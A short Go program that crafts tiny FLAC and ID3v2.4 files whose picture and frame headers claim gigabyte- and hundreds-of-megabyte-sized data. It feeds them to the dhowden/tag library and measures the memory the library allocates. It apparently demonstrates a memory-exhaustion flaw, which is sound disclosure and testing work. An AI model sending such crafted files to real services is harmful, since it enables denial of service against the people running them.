package main

import (
	"bytes"
	"encoding/binary"
	"fmt"
	"runtime"

	"github.com/dhowden/tag"
)

func main() {
	fmt.Printf("%-34s %-11s %-16s %s\n", "file", "its size", "memory asked for", "result")
	try("FLAC, picture says 4 GiB", flacPicture(0xFFFFFFFF))
	try("ID3v2.4, a frame says 256 MiB", id3Frame(1<<28-1))
}

func try(name string, file []byte) {
	var before, after runtime.MemStats
	runtime.ReadMemStats(&before)
	_, err := tag.ReadFrom(bytes.NewReader(file))
	runtime.ReadMemStats(&after)
	asked := (after.TotalAlloc - before.TotalAlloc) >> 20
	fmt.Printf("%-34s %-11s %-16s %v\n", name, fmt.Sprintf("%d bytes", len(file)), fmt.Sprintf("%d MiB", asked), err)
}

// flacPicture is a FLAC file with one PICTURE block that claims to hold
// `length` bytes of image, and then ends.
func flacPicture(length uint32) []byte {
	var pic bytes.Buffer
	for _, field := range []uint32{3, 9} { // picture type 3 (front cover), MIME type length
		binary.Write(&pic, binary.BigEndian, field)
	}
	pic.WriteString("image/png")
	for _, field := range []uint32{0, 0, 0, 0, 0, length} { // description, width, height, depth, colours, data length
		binary.Write(&pic, binary.BigEndian, field)
	}
	pic.WriteString("tiny")

	var b bytes.Buffer
	b.WriteString("fLaC")
	b.WriteByte(0x80 | 6) // last block, type 6 = picture
	b.Write([]byte{0, 0, byte(pic.Len())})
	b.Write(pic.Bytes())
	return b.Bytes()
}

// id3Frame is an ID3v2.4 file whose only frame claims to hold `length` bytes, and then ends.
func id3Frame(length int) []byte {
	var b bytes.Buffer
	b.WriteString("ID3\x04\x00\x00")
	b.Write([]byte{0x7f, 0x7f, 0x7f, 0x7f})
	b.WriteString("APIC")
	b.Write([]byte{byte(length >> 21 & 0x7f), byte(length >> 14 & 0x7f), byte(length >> 7 & 0x7f), byte(length & 0x7f)})
	b.Write([]byte{0, 0})
	b.WriteString("tiny")
	return b.Bytes()
}
